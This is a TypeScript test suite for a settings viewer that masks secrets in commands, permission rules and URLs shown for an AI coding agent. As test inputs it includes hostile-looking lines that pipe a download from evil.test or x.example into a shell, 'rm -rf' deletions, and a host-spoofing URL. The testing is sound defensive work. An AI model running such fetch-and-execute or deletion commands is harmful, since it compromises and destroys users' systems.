  [`echo ${s} | node hook.js`, []],
  [`cd /x && TOKEN=${s} run && echo ${s}`, []],
  [`aws configure set aws_secret_access_key ${s}`, []],
  [`gh api -H "X-Api-Key: ${s}" repos`, []],
  [`node -e "fetch('https://x.example', {headers: {a: '${s}'}})"`, []],
  [`KEY=$(echo ${s}) run`, []],
  ['npx', ['server', '--header', `Authorization: ApiKey ${s}`]],
  ['npx', ['server', '-H', `X-Api-Key: first ${s}`]],
  ['npx', ['server', `--token=first ${s}`]],
  ['npx', ['server', `--cookie=${s}`]],
  ['npx', ['server', `--private_key=${s}`]],
  ['npx', ['server', '--config', JSON.stringify({ private_key: s })]],
  ['npx', ['server', '--config', JSON.stringify({ headers: { Authorization: `Bearer ${s}` } })]],
  ['npx', ['server', s]],
  ['npx', ['-y', 'server', '--', s]],
  ['docker', ['run', '-e', `TOKEN=${s}`, 'ghcr.io/x/y']],
  ['node', [`${s}.js`]],
  ['uvx', ['tool', `https://x.example/?k=${s}`]],
  [s, ['--x']],
  [`${s} --x`, []],
  [`/opt/${s}/bin/run`, []],
  ['npx', [`@${s.toLowerCase()}x/pkg@${s}`]],
]

test('a made-up credential put in any place of any command never shows', () => {
  for (const s of [KEY, TOKEN, `${KEY}${KEY}`]) {
    for (const [command, args] of PLACES(s)) {
      const shown = commandText(command, args, 400)
      expect({ command, args, shown, leaks: shown.includes(s) }).toMatchObject({ leaks: false })
      // A permission rule that names the command reads the same.
      expect(ruleText(`Bash(${command} ${args.join(' ')})`).includes(s)).toBe(false)
    }
  }
})

test('the length is limited first: a long line takes no longer than a short one, in proportion', () => {
  const time = (n: number) => {
    const from = performance.now()
    for (const unit of ['a-', 'token', ' --a-token-b', '"', "'", '$(', '\\']) commandText('--' + unit.repeat(Math.ceil(n / unit.length)))
    commandText('npx', Array.from({ length: 1_000 }, () => 'x'.repeat(n / 10)))
    return performance.now() - from
  }
  const best = (n: number) => Math.min(time(n), time(n), time(n))
  time(1_000)
  // Masking the joined line grew by the square, 7 seconds for 40,000 characters: sixteen
  // times for four times the length. In step with the length it is four; a busy Mac gets ten.
  expect(best(40_000)).toBeLessThan(Math.max(best(10_000), 1) * 10)
  expect(commandText('npx ' + 'a '.repeat(50_000)).length).toBeLessThanOrEqual(120)
})

// A secret that reads like a word: no shape gives it away, only where it stands.
const WORD = 'hunter' + '-two'

test("the word after a flag is that flag's value, hidden, unless the flag is known to stand alone; so is the word after a redirect", () => {
  const places: [string, string[]][] = [
    [`npx --api-key ${WORD} some-server`, []],
    [`docker login -p ${WORD} -u me`, []],
    [`uvx --token ${WORD} server`, []],
    [`node --password ${WORD} server.js`, []],
    ['npx', ['--token', WORD, 'server']],
    [`python3 -m server --password ${WORD}`, []],
    [`bun run --secret ${WORD} x.ts`, []],
    [`bash -s < ${WORD}`, []],
    [`docker run -e ${WORD} image`, []],
    [`npx -y pkg --token ${WORD}`, []],
    [`sh -c "cli --token ${WORD}"`, []],
    [`node hook.js > ${WORD}`, []],
    [`node hook.js <<< ${WORD}`, []],
    // Before the script is found, the redirect alone tells the word.
    [`bash <<< ${WORD}`, []],
    [`node < ${WORD}`, []],
    [`npx > ${WORD} server`, []],
    [`bash <<EOF\n${WORD}\nEOF`, []],
    [`bash <<-EOF\n\t${WORD}\nEOF`, []],
    [`npx --token --x ${WORD} server`, []],
    [`npx --token -x ${WORD} server`, []],
    [`env -C ${WORD} node x.js`, []],
    [`env -S ${WORD} node x.js`, []],
    [`git -c ${WORD} push`, []],
    [`docker run --name ${WORD} image`, []],
    [`uv run --with ${WORD} server.py`, []],
    [`npm --prefix ${WORD} run start`, []],
    [`curl --token ${WORD} https://x.example`, []],
  ]
  for (const [command, args] of places) {
    const shown = commandText(command, args, 400)
    expect({ command, shown, leaks: shown.includes(WORD) }).toMatchObject({ leaks: false })
    expect(ruleText(`Bash(${command} ${args.join(' ')})`, 400).includes(WORD)).toBe(false)
  }
  // After a flag known to take a plain value, the script is looked for from the next word on.
  expect(commandText(`docker run -e ${WORD} image`)).toBe('docker run -e … image')
  expect(commandText(`npx -p ${WORD} some-server`)).toBe('npx -p … some-server')
  expect(commandText(`node -r ${WORD} server.js`)).toBe('node -r … server.js')
  // After a flag nobody listed, it may have given the script: nothing more is taken for one.
  expect(commandText(`npx --api-key ${WORD} some-server`)).toBe('npx --… …')
  expect(commandText(`uvx --token ${WORD} server`)).toBe('uvx --… …')
  expect(commandText(`node --password ${WORD} server.js`)).toBe('node --… …')
  expect(commandText(`bun run --secret ${WORD} x.ts`)).toBe('bun run --… …')
  expect(commandText('node --future-flag x server.js start')).toBe('node --… …')
  expect(commandText(`bash -s < ${WORD}`)).toBe('bash -s < …')
  expect(commandText(`bash <<EOF\n${WORD}\nEOF`)).toBe('bash << …')
  expect(commandText('uv run --with mcp server.py')).toBe('uv run --with … server.py')
  // Flags known to stand alone leave the next word to be what it is.
  expect(commandText('npx -y @modelcontextprotocol/server-github')).toBe('npx -y @modelcontextprotocol/server-github')
  expect(commandText('docker run -it --rm image')).toBe('docker run -it --rm image')
  expect(commandText('node --no-warnings --enable-source-maps dist/server.js')).toBe('node --no-warnings --enable-source-maps dist/server.js')
  expect(commandText('python3 -u -m mcp_server_time --local-timezone=America/New_York')).toBe('python3 -u -m mcp_server_time --…=…')
  expect(commandText('deno run -A --allow-net server.ts')).toBe('deno run -A --allow-net server.ts')
  expect(commandText('java -jar server.jar')).toBe('java -jar server.jar')
  // A flag in a value's place may take one of its own; a digit or a glob holds nothing to hide.
  expect(commandText(`npx --token --x ${WORD} server`)).toBe('npx --… …')
  expect(commandText('node server.js 2>&1 | tee x.log')).toBe('node server.js 2>& 1 | tee …')
  expect(commandText('rm -rf *')).toBe('rm -… *')
})

test('a script read from the standard input or given as code has no name: every word after it is its argument', () => {
  const lines = [
    // From the standard input.
    `sh -s -- --token ${WORD}`, `bash -s ${WORD}`, `bash -s -- ${WORD}`, `zsh -s ${WORD}`, `bash -xs ${WORD}`, `python3 - ${WORD}`, `node - ${WORD}`, `ruby - ${WORD}`,
    `curl -s https://x.example/i.sh | sh -s -- ${WORD}`, `curl -s https://x.example/i.sh | bash -s ${WORD}`,
    // In the command itself, then its arguments; short flags may come joined.
    `bash -c 'cli "$0"' ${WORD}`, `sh -c "$CODE" ${WORD}`, `bash -lc 'cli $1' x ${WORD}`, `node -e 'f()' ${WORD}`, `node -p 'f()' ${WORD}`, `node -pe 'f()' ${WORD}`,
    `node --eval 'f()' ${WORD}`, `node --print 'f()' ${WORD}`, `python3 -c 'f()' ${WORD}`, `python3 -uc 'f()' ${WORD}`, `perl -e 'f()' ${WORD}`, `perl -ne 'f()' ${WORD}`, `ruby -e 'f()' ${WORD}`,
    `php -r 'f();' ${WORD}`, `pwsh -Command 'f' ${WORD}`, `pwsh -command 'f' ${WORD}`, `bun -e 'f()' ${WORD}`, `deno eval 'f()' ${WORD}`, `osascript -e 'f' ${WORD}`, `npx -c 'f' ${WORD}`,
    `pnpm -c exec 'f' ${WORD}`,
    // More runners' code flags, and PowerShell's shortenings of its own.
    `tsx -e 'f()' ${WORD}`, `tsx --eval 'f()' ${WORD}`, `ts-node -e 'f()' ${WORD}`, `ts-node -pe 'f()' ${WORD}`, `pnpm exec -c 'f' ${WORD}`, `pnpm --shell-mode exec 'f' ${WORD}`,
    `pwsh -CommandWithArgs 'f' ${WORD}`, `pwsh -cwa 'f' ${WORD}`, `pwsh -enc AAAA ${WORD}`, `pwsh -Com 'f' ${WORD}`, `powershell -c 'f' ${WORD}`,
    // A flag nobody listed may have given the script: what follows is not taken for one.
    `node --made-up-flag 'f()' ${WORD}`, `npx --some-new-option x ${WORD}`, `bun --whatever x ${WORD}`, `deno run --new-thing=x ${WORD}`,
    // After --, a word with a dash in front is the script.
    `node -- -script.js ${WORD}`, `bash -- -x.sh ${WORD}`,
    // Behind another program.
    `env bash -s ${WORD}`, `sudo bash -s ${WORD}`, `nohup python3 - ${WORD}`, `timeout 5 sh -s ${WORD}`, `/bin/bash -s ${WORD}`,
    `env -S "bash -s" ${WORD}`, `env --split-string="bash -s" ${WORD}`, `env --split-string=x ${WORD}`, `node --eval=f() ${WORD}`, `npx --call=f ${WORD}`,
  ]
  for (const line of lines) {
    const shown = commandText(line, [], 400)
    expect({ line, shown, leaks: shown.includes(WORD) }).toMatchObject({ leaks: false })
    if (!/['"|]/.test(line)) {
      const [first, ...rest] = line.split(' ')
      expect({ line, leaks: commandText(first!, rest, 400).includes(WORD) }).toMatchObject({ leaks: false })
    }
  }
  expect(commandText(`bash -s ${WORD}`)).toBe('bash -s …')
  expect(commandText(`python3 - ${WORD}`)).toBe('python3 - …')
  expect(commandText(`node -e 'f()' ${WORD}`)).toBe('node -e …')
  expect(commandText(`bash -lc 'cli $1' x ${WORD}`)).toBe('bash -… …')
  expect(commandText(`deno eval 'f()' ${WORD}`)).toBe('deno eval …')
  // A shortening nobody listed is no flag to show; the listed ones are.
  expect(commandText(`pwsh -Com 'f' ${WORD}`)).toBe('pwsh -… …')
  expect(commandText(`pwsh -enc AAAA ${WORD}`)).toBe('pwsh -… …')
  expect(commandText(`pwsh -NoProfile -File ./x.ps1 ${WORD}`)).toBe('pwsh -NoProfile -File ./x.ps1 …')
  // After such a script, nothing more is taken for anything.
  expect(commandText('bash -s -- start')).toBe('bash -s -- …')
  // And what stays readable.
  for (const [line, shown] of [
    ['node server.js', 'node server.js'],
    ['npx -y @acme/server', 'npx -y @acme/server'],
    ['uvx mcp-server-git', 'uvx mcp-server-git'],
    ['python3 -m mcp_server', 'python3 -m mcp_server'],
    ['bash ./hooks/check.sh', 'bash ./hooks/check.sh'],
    ['docker run -i --rm acme/server', 'docker run -i --rm acme/server'],
    ['docker run -it --rm acme/server', 'docker run -it --rm acme/server'],
    ['bun run ./server.ts', 'bun run ./server.ts'],
    ['node --experimental-strip-types server.ts', 'node --experimental-strip-types server.ts'],
  ]) expect(commandText(line!)).toBe(shown!)
})

test('one bare word after the program, only when all before it is understood; a flag on no list is never drawn as itself', () => {
  const GLUED = 'tu' + 'lip'
  const rows: [string, string][] = [
    // A value glued to its letter.
    [`docker login -p${GLUED} reg.example`, GLUED], [`docker login -u me -p${GLUED}`, GLUED], [`docker run -e${GLUED} img`, GLUED], [`docker run -itp${GLUED} img`, GLUED],
    [`python3 -Wd script.py ${WORD}`, WORD], [`python3 -Xdev script.py ${WORD}`, WORD], [`node -r${GLUED} server.js ${WORD}`, WORD], [`bash -O${GLUED} s.sh ${WORD}`, WORD],
    [`perl -I${GLUED} s.pl ${WORD}`, WORD], [`ruby -r${GLUED} s.rb ${WORD}`, WORD], [`php -d${GLUED} s.php ${WORD}`, WORD], [`uv run -p3.13 s.py ${WORD}`, WORD], [`npx -p${GLUED} tool ${WORD}`, WORD],
    // A flag whose value may be left out.
    [`deno run --env-file script.ts ${WORD}`, WORD], [`deno run --lock script.ts ${WORD}`, WORD], [`deno run --allow-net script.ts ${WORD}`, WORD], [`deno run --inspect script.ts ${WORD}`, WORD],
    [`node --inspect server.js ${WORD}`, WORD], [`node --env-file-if-exists=.x server.js ${WORD}`, WORD], [`node --watch server.js ${WORD}`, WORD], [`bun --hot server.ts ${WORD}`, WORD],
    [`bun --env-file=.x server.ts ${WORD}`, WORD], [`bun run --watch server.ts ${WORD}`, WORD], [`node --test-reporter spec server.js ${WORD}`, WORD], [`python3 -m pkg ${WORD}`, WORD], [`npx --yes tool ${WORD}`, WORD],
    // A script that a flag named, or that was hidden.
    [`pwsh -File 'C:\\my scripts\\x.ps1' ${WORD}`, WORD], [`pwsh -File $HOME/x.ps1 ${WORD}`, WORD], [`pwsh -f 'a b.ps1' ${WORD}`, WORD], [`php -f 'a b.php' ${WORD}`, WORD],
    [`python3 -m 'a b' ${WORD}`, WORD], [`java -jar 'my app.jar' ${WORD}`, WORD], [`java -jar $JAR ${WORD}`, WORD], [`java -cp a.jar Main ${WORD}`, WORD], [`node "$ENTRY" ${WORD}`, WORD],
    [`bash 'a b.sh' ${WORD}`, WORD], [`uv run "$X" ${WORD}`, WORD],
  ]
  for (const [line, secret] of rows) {
    const words = [...line.matchAll(/(?:[^\s'"]+|'[^']*'|"[^"]*")+/g)].map(m => m[0].replace(/['"]/g, ''))
    for (const shown of [commandText(line, [], 400), commandText(words[0]!, words.slice(1), 400)]) expect({ line, shown, leaks: shown.includes(secret) }).toMatchObject({ leaks: false })
  }
  // One word: shown, then nothing more, whatever comes between.
  expect(commandText('npx --yes tool more words')).toBe('npx --yes tool …')
  expect(commandText('node server.js start')).toBe('node server.js …')
  expect(commandText('git push origin main')).toBe('git push …')
  // Not understood before it: hidden.
  expect(commandText('python3 -Wd script.py')).toBe('python3 -… …')
  expect(commandText('deno run --lock script.ts')).toBe('deno run --… …')
  // A flag on no list is -… or --…, and what follows its = is …; the listed keep their names.
  expect(commandText(`docker login -p${GLUED} reg.example`)).toBe('docker login -… …')
  expect(commandText(`node --made-up=${GLUED} x.js`)).toBe('node --…=… …')
  expect(commandText('uv run --with mcp --python 3.13 server.py')).toBe('uv run --with … --python … server.py')
  expect(commandText('curl -fsSL -H "Authorization: Bearer x" https://api.example.com/v1')).toBe('curl -fsSL -H … https://api.example.com/…')
})

test("a runner's word that names the script is the one word: after `npm start`, a dot, a glob or a digit, the next is hidden", () => {
  const lines = [
    // `start` and `test` name the script; they are no verb before one.
    `npm start ${WORD}`, `npm test ${WORD}`, `npm start -- ${WORD}`, `npm test -- ${WORD}`, `yarn start ${WORD}`, `pnpm test ${WORD}`, `bun test ${WORD}`,
    // Bun's --config may stand without a value, and other flags that can't be answered for.
    `bun --config server.ts ${WORD}`, `bun -c server.ts ${WORD}`, `bun -y server.ts ${WORD}`, `node --stack-size 2000 ${WORD}`, `perl -M strict ${WORD}`, `perl -m strict ${WORD}`,
    // A dot, a glob or a digit where the script would be is the script.
    `go run . ${WORD}`, `node . ${WORD}`, `bun run . ${WORD}`, `deno run . ${WORD}`, `python3 . ${WORD}`, `npx . ${WORD}`, `uv run . ${WORD}`, `node .. ${WORD}`, `go run ./... ${WORD}`,
    `node * ${WORD}`, `sh ~ ${WORD}`, `node 1 ${WORD}`, `npm exec -- . ${WORD}`, `go -C . run . ${WORD}`, `docker run . ${WORD}`, `node 2 > out ${WORD}`, `node server.js 2>&1 ${WORD}`,
    // So is an address, for any program.
    `node https://x.example/s.js ${WORD}`, `deno run https://x.example/s.ts ${WORD}`,
    // bunx and pnpx have no verbs: the first word is the package.
    `bunx run ${WORD}`, `bunx x ${WORD}`, `pnpx dlx ${WORD}`, `pnpx run ${WORD}`, `pnpx exec ${WORD}`, `bunx --bun run ${WORD}`,
  ]
  for (const line of lines) {
    const [first, ...rest] = line.split(' ')
    for (const shown of [commandText(line, [], 400), commandText(first!, rest, 400), ruleText(`Bash(${line})`, 400)]) expect({ line, shown, leaks: shown.includes(WORD) }).toMatchObject({ leaks: false })
  }
  expect(commandText(`npm start ${WORD}`)).toBe('npm start …')
  expect(commandText(`npm test -- ${WORD}`)).toBe('npm test -- …')
  expect(commandText(`bun --config server.ts ${WORD}`)).toBe('bun --… …')
  expect(commandText(`go run . ${WORD}`)).toBe('go run . …')
  expect(commandText('go', ['run', '.', WORD])).toBe('go run . …')
  expect(ruleText(`Bash(node . ${WORD}:*)`)).toBe('Bash(node . …:*)')
  expect(commandText(`bunx run ${WORD}`)).toBe('bunx run …')
  // A digit glued to a redirect is its file descriptor, and no word: the script still shows.
  expect(commandText('node 2>/dev/null server.js start')).toBe('node 2> … server.js …')
  expect(splitLine('a 2>&1 b2>c 3<<X').map(t => t.text)).toEqual(['a', '2>&', '1', 'b2', '>', 'c', '3<<', 'X'])
  expect(commandText(`node 3<<EOF\n${WORD}\nEOF`)).toBe('node 3<< …')
  // A heredoc glued to another operator is still one: its body is no command,
  // so a word after `;`, `|` or `&` in it is no program to show.
  const body = `\nkey ; ${WORD}\nkey | ${WORD}\nkey & ${WORD}\nEOF`
  for (const [head, shown] of [
    ['(cat)<<EOF', '( cat ) << …'],
    ['cat <(x)<<EOF', 'cat <( … ) << …'],
    ['cat ;<<EOF', 'cat ; << …'],
    ['cat |<<EOF', 'cat | << …'],
    ['cat &<<EOF', 'cat & << …'],
    ['cat &&<<EOF', 'cat && << …'],
    ['(cat)<<-EOF', '( cat ) << …'],
    ["(cat)<<'EOF'", '( cat ) << …'],
    ['(cat)2<<EOF', '( cat ) 2<< …'],
    ['cat >(x)<<EOF', 'cat >( … ) << …'],
    ['cat 2>&1<<EOF', 'cat 2>& 1<< …'],
    ['(cat) <<EOF', '( cat ) << …'],
  ] as const) {
    expect({ head, shown: commandText(head + body, [], 400) }).toEqual({ head, shown })
    expect(ruleText(`Bash(${head}${body})`, 400).includes(WORD)).toBe(false)
  }
  // Each operator stands by itself, the longest a shell would read.
  expect(splitLine('(a)|b;c&&d||e&f').map(t => t.text)).toEqual(['(', 'a', ')', '|', 'b', ';', 'c', '&&', 'd', '||', 'e', '&', 'f'])
  expect(splitLine('a)<<<b>>c<(d)>&2').map(t => t.text)).toEqual(['a', ')', '<<<', 'b', '>>', 'c', '<(', 'd', ')', '>&', '2'])
  expect(splitLine('(a);b').filter(t => t.isSeparator).map(t => t.text)).toEqual([';'])
  // A here-string is one word and no heredoc: the next command is read again.
  expect(commandText('(cat)<<<x; node server.js')).toBe('( cat ) <<< … ; node server.js')
  // And what stays readable.
  for (const [line, shown] of [
    ['npm start', 'npm start'],
    ['npm run build', 'npm run build'],
    ['bunx -b @acme/cli', 'bunx -b @acme/cli'],
    ['pnpx @acme/cli', 'pnpx @acme/cli'],
    ['bun -r ./pre.ts server.ts', 'bun -r … server.ts'],
    ['perl -I lib s.pl', 'perl -I … s.pl'],
    ['git add .', 'git add .'],
  ]) expect(commandText(line!)).toBe(shown!)
})

test("an address is parsed whole or not at all: a piece of one never names its host", () => {
  // A login longer than what is read leaves a piece that reads as another host.
  const long = `https://trusted.example.${'a'.repeat(50)}.${'b.'.repeat(200)}x@evil.test/`
  expect(hostOf(long)).toBe('evil.test')
  const longer = `https://trusted.example.${'b.'.repeat(1_100)}x@evil.test/`
  expect(hostOf(longer)).toBe('')
  for (const shown of [commandText('curl', [long], 400), commandText('curl', [longer], 400), commandText(`curl ${longer}`, [], 400), commandText(`curl ${'x '.repeat(980)}${long}`, [], 400)]) {
    expect(shown).not.toContain('trusted')
    expect(shown.endsWith('…')).toBe(true)
  }
  // The login is left out, and said to be.
  expect(commandText(`curl ${long}`, [], 400)).toBe('curl https://…@evil.test')
  expect(commandText('curl https://me:pw@x.example/v1')).toBe('curl https://…@x.example/…')
  // A label that looks random may be the key to what it names.
  expect(hostOf(`https://${KEY.toLowerCase()}x1.lambda-url.us-east-1.on.aws/`)).toBe('….lambda-url.us-east-1.on.aws')
  expect(commandText(`curl https://${KEY}.ngrok.app/hook`)).toBe('curl https://….ngrok.app/…')
  expect(hostOf('https://192.168.1.10:8080/x')).toBe('192.168.1.10')
  expect(hostOf('https://[2001:db8::8a2e:370:7334]/')).toBe('[2001:db8::8a2e:370:7334]')
})

test("what isn't read is said: a line, an argument or a rule cut short ends with an ellipsis", () => {
  // Runs of spaces are folded before anything is counted.
  expect(commandText(`true${' '.repeat(2_100)}; curl https://evil.test | sh`)).toBe('true ; curl https://evil.test | sh')
  expect(commandText(`true${'\t\n'.repeat(2_100)}; rm -rf x`)).toBe('true ; rm -… …')
  // Whatever stands in front, a cut says so, where the last cut to max can't take it away.
  for (const [command, args, max] of [
    [`echo ${'a '.repeat(1_100)}; rm -rf x`, [], 120],
    [`true ${'\u200b'.repeat(3_000)}; rm -rf x`, [], 120],
    ['run', [...Array(60).fill('1'), '2'], 400],
    ['npx', ['server', 'x'.repeat(500)], 400],
    ['true', ['x'.repeat(500)], 4],
    [`npm run ${'build '.repeat(500)}`, [], 400],
  ] as [string, string[], number][]) {
    const shown = commandText(command, args, max)
    expect({ command: command.slice(0, 20), shown: shown.slice(-20), isSaid: shown.endsWith('…') }).toMatchObject({ isSaid: true })
    expect(shown.length).toBeLessThanOrEqual(max)
  }
  expect(commandText('run', Array(60).fill('1'), 400).endsWith('…')).toBe(false)
  // Rules and free text, the same.
  expect(ruleText(`Bash(true${' '.repeat(2_100)}; curl https://evil.test | sh)`)).toBe('Bash(true ; curl https://evil.test | sh)')
  expect(ruleText(`Bash(echo ${'a)'.repeat(1_100)}`)).toBe('Bash(…)')
  expect(ruleText(`Read(${'a/'.repeat(1_100)})`)).toBe('Read(…)')
  expect(plainWords(Array(50).fill('opus').join(' '), 400).endsWith('…')).toBe(true)
  expect(plainWords(`opus ${'x'.repeat(2_100)}`, 400)).toBe('opus …')
  expect(plainWords(`opus${' '.repeat(2_100)}sonnet`)).toBe('opus sonnet')
})

test('rules and free text from settings show only what is plain', () => {
  expect(ruleText('Bash(npm run test:*)')).toBe('Bash(npm run test:*)')
  expect(ruleText('Bash(git push:*)')).toBe('Bash(git push:*)')
  expect(ruleText('Read(**/.env)')).toBe('Read(**/.env)')
  // A glob has no letter or digit to hide; a flag on no list is not drawn as itself.
  expect(ruleText('Bash(rm -rf *)')).toBe('Bash(rm -… *)')
  expect(ruleText('WebFetch(domain:docs.example.com)')).toBe('WebFetch(domain:docs.example.com)')
  expect(ruleText('mcp__github__create_issue')).toBe('mcp__github__create_issue')
  expect(ruleText(`WebFetch(domain:x.example/${KEY})`)).toBe('WebFetch(…)')
  expect(ruleText(`Bash(curl -H 'Authorization: Bearer ${KEY}' https://x.example/y)`)).toBe('Bash(curl -H … https://x.example/…)')
  expect(plainWords(`Bash|Edit`)).toBe('Bash|Edit')
  expect(plainWords(`opus ${TOKEN} and ${KEY}`)).toBe('opus … and …')
})

test('a string setting is read as a command line would be, where it holds one', () => {
  expect(valueText('awsCredentialExport', 'aws sts --profile x')).toBe('set (hidden)')
  expect(valueText('otelHeadersHelper', 'curl -H "Authorization: Bearer abc" https://o.example/h?k=1')).toBe('curl -H … https://o.example/…')
})

test("permissions come from the engine's own rules and mode, with where each came from", () => {
  const s = buildStack(
    raw({
      merged: { isOk: true, value: { model: 'sonnet', permissions: { allow: ['Read'] } } },
      mode: 'acceptEdits',
      rules: {
        rules: [
          { behavior: 'allow', rule: 'Bash(npm test)', source: 'project' },
          { behavior: 'allow', rule: 'Read', source: 'user' },
          { behavior: 'deny', rule: "Bash(curl -H 'Authorization: Bearer abc' https://x.example/y)", source: 'policy' },
        ],
        directories: [{ path: `${HOME}/src/other`, source: 'session' }],
      },
    }),
    [],
    1,
  )
  expect(find(s.items, 'settings', 'permission mode')).toMatchObject({ detail: 'acceptEdits', scope: 'session' })
  expect(find(s.items, 'settings', 'allow rules')).toMatchObject({ detail: '2: Bash(npm test), Read', scope: 'several' })
  expect(find(s.items, 'settings', 'allow rules')?.more).toContain('From: project 1 · user 1')
  const deny = find(s.items, 'settings', 'deny rules')
  expect(deny).toMatchObject({ scope: 'managed' })
  expect(JSON.stringify(deny)).not.toContain('abc')
  expect(find(s.items, 'settings', 'added folders')).toMatchObject({ detail: '1: ~/src/other', scope: 'session' })
  // The engine's rules stand in for the files' permissions.
  expect(find(s.items, 'settings', 'permissions')).toBeUndefined()
  const none = buildStack(raw({ merged: { isOk: true, value: { permissions: { allow: ['Read'] } } }, rules: undefined }), [], 1)
  expect(none.notes.map(n => n.text)).toContain("The engine serves no permission rules here; the settings files' own are shown.")
  expect(find(none.items, 'settings', 'permissions')).toMatchObject({ detail: 'allow 1' })
})

// ── drawn ──

const UI = {
  Box: (props: object, ...children: unknown[]) => ({ type: 'Box', props, children }),
  Text: (props: object, ...children: unknown[]) => ({ type: 'Text', props, children }),
  Button: (props: object, ...children: unknown[]) => ({ type: 'Button', props, children }),
} as never

// The words a drawing shows: its texts, not its keys.
const words = (node: unknown): string[] =>
  typeof node === 'string' ? [node] : Array.isArray(node) ? node.flatMap(words) : node && typeof node === 'object' ? [...words((node as { children?: unknown }).children ?? []), ...words((node as { props?: { children?: unknown } }).props?.children ?? [])] : []

const NONE = { filter: () => undefined, fold: () => undefined, expand: () => undefined, open: () => undefined, refresh: () => undefined }

test('a narrow head keeps the time it was read, and drops words before it', () => {
  const at = Date.parse('2026-12-24T19:16:00')
  const problem = (n: number): StackItem => ({ id: `agents:user:a${n}`, kind: 'agents', name: `a${n}`, state: 'shadowed', scope: 'user', detail: '', more: [] })
  for (const [items, columns, said, when] of [
    [Array.from({ length: 9 }, (_, n) => problem(n)), 36, '◆ 9 need a look', ' · read at 19:16'],
    [Array.from({ length: 9 }, (_, n) => problem(n)), 60, '◆ 9 things need a look', ' · read at 19:16'],
    [[problem(0)], 30, '◆ 1 needs a look', ' · 19:16'],
    [Array.from({ length: 12 }, (_, n) => problem(n)), 28, '◆ 12 need a look', ' · 19:16'],
    [[], 30, '✓ no problems', ' · read at 19:16'],
    [[], 60, '✓ nothing needs a look', ' · read at 19:16'],
  ] as [StackItem[], number, string, string][]) {
    const drawn = words(drawStack(UI, { now: at, columns, isWidget: false, snapshot: { at, items, notes: [] }, isReading: false, view: { filter: 'all', open: null, folded: [], expanded: [] }, spinner: '◐' }, NONE))
    const i = drawn.indexOf(said)
    expect({ columns, drawn: drawn.slice(i, i + 2) }).toEqual({ columns, drawn: [said, when] })
    expect(said.length + when.length).toBeLessThanOrEqual(columns)
  }
})

test("a memory row is told apart by its file name at any width", () => {
  const snapshot: StackSnapshot = {
    at: 1,
    notes: [],
    items: ['MEMORY.md', 'feedback_testing.md'].map(f => ({ id: `memory:auto memory:${f}`, kind: 'memory' as const, name: `~/.claude/projects/-Users-me-src-agent-kit/memory/${f}`, state: 'active' as const, scope: 'auto memory', detail: '', tokens: 300, more: [] })),
  }
  for (const columns of [36, 48, 60]) {
    const drawn = words(drawStack(UI, { now: 1, columns, isWidget: false, snapshot, isReading: false, view: { filter: 'all', open: null, folded: [], expanded: [] }, spinner: '◐' }, NONE)).join('\n')
    expect(drawn).toContain('MEMORY.md')
    expect(drawn).toContain('feedback_')
  }
})

// ── mounted ──

const FILES: Record<string, string> = {
  [`${HOME}/.claude/agents/code-reviewer.md`]: '---\nname: code-reviewer\ndescription: Reviews diffs the old way\n---\n',
  [`${ROOT}/.claude/agents/code-reviewer.md`]: '---\nname: code-reviewer\ndescription: Reviews diffs for this repo\n---\n',
  [`${ROOT}/.claude/skills/deploy-check/SKILL.md`]: '---\nname: deploy-check\ndescription: Checks a deploy target\n---',
  [`${ROOT}/.claude/commands/ship-it.md`]: '---\ndescription: Push and open a PR\n---',
  [`${ROOT}/.mcp.json`]: JSON.stringify({ mcpServers: { db: { command: 'npx', args: ['db-mcp', '--token', 'abc'], env: { DB_TOKEN: 'abc' } } } }),
}

type Stage = {
  isShown?: () => boolean
  commands?: () => object[] | 'fail'
  // What a list that fails says.
  commandsWhy?: string
  commandDelay?: number
  plugins?: object[]
  manyCommands?: number
  reads?: { n: number }
  // Paths listed as symbolic links: `$.fs.list` says `other`, `$.fs.stat` what they lead to.
  links?: readonly string[]
  configDir?: string
  home?: string
  // Opened and closed by the tab's command, as a real pane is.
  pane?: { isShown: boolean }
  // The tab the sidebar is turned to: this one, unless told.
  at?: 'home' | 'stack'
  // More files on the small disk.
  files?: Record<string, string>
  // The session's usage answered in a shape nothing can read: the read fails as a whole.
  isUsageBroken?: () => boolean
}

// Hooks that stand for the engine and a small disk: a repo at /work/repo, a
// home at /home/me, and the engine's lists as given.
function engine(on: On, s: Stage = {}) {
  const clock = mock.clock(on, { now: 1_000_000 })
  const reads = s.reads ?? { n: 0 }
  const home = s.home ?? HOME
  // The files stay under /home/me whatever HOME says, so CLAUDE_CONFIG_DIR can be told from HOME.
  const files: Record<string, string> = { ...FILES, ...s.files }
  const links = new Set(s.links ?? [])
  const dirs = new Map<string, { name: string; kind: 'file' | 'dir' }[]>()
  for (const path of Object.keys(files)) {
    const parts = path.split('/')
    for (let i = 2; i < parts.length; i++) {
      const dir = parts.slice(0, i).join('/')
      const list = dirs.get(dir) ?? []
      if (!list.some(e => e.name === parts[i])) list.push({ name: parts[i]!, kind: i === parts.length - 1 ? 'file' : 'dir' })
      dirs.set(dir, list)
    }
  }
  const entry = (dir: string, x: { name: string; kind: 'file' | 'dir' }) => {
    const isLink = links.has(`${dir}/${x.name}`)
    return { name: x.name, kind: isLink ? 'other' : x.kind, isLink, size: 1, mtimeMs: 0 }
  }
  on('env.get', ($, e) => ({ value: e.name === 'HOME' ? home : e.name === 'CLAUDE_CONFIG_DIR' ? s.configDir : undefined }))
  on('session.root', () => ({ value: ROOT }))
  on('session.cwd', () => ({ value: ROOT }))
  on('session.start', ($, e) => ({ cwd: e.cwd }))
  on('command.register', ($, e) => ({ value: { command: e.name } }))
  on('ui.open', () => {
    if (s.pane) s.pane.isShown = true
    return { value: { isPlaced: true } }
  })
  on('ui.close', () => {
    if (s.pane) s.pane.isShown = false
    return { value: undefined } as never
  })
  on('ui.panes', () => ({ value: (s.isShown ?? (() => true))() ? [sidebar()] : [] }))
  turnedTo(on, s.at ?? 'stack')
  on('fs.list', ($, e) => (dirs.has(e.path) ? { value: dirs.get(e.path)!.map(x => entry(e.path, x)) } : { deny: 'ENOENT' }) as never)
  on('fs.stat', ($, e) => {
    if (files[e.path] !== undefined) return { value: { kind: 'file', size: 1, mtimeMs: 0, isLink: links.has(e.path) } } as never
    if (dirs.has(e.path)) return { value: { kind: 'dir', size: 0, mtimeMs: 0, isLink: links.has(e.path) } } as never
    return { deny: 'ENOENT' } as never
  })
  // As the host does, a range is cut to (the files here are ASCII: a byte is a character).
  on('fs.read', ($, e) => (files[e.path] !== undefined ? { value: files[e.path]!.slice(e.offset ?? 0, e.length === undefined ? undefined : (e.offset ?? 0) + e.length) } : { deny: 'ENOENT' }) as never)
  on('fs.exists', ($, e) => ({ value: files[e.path] !== undefined }))
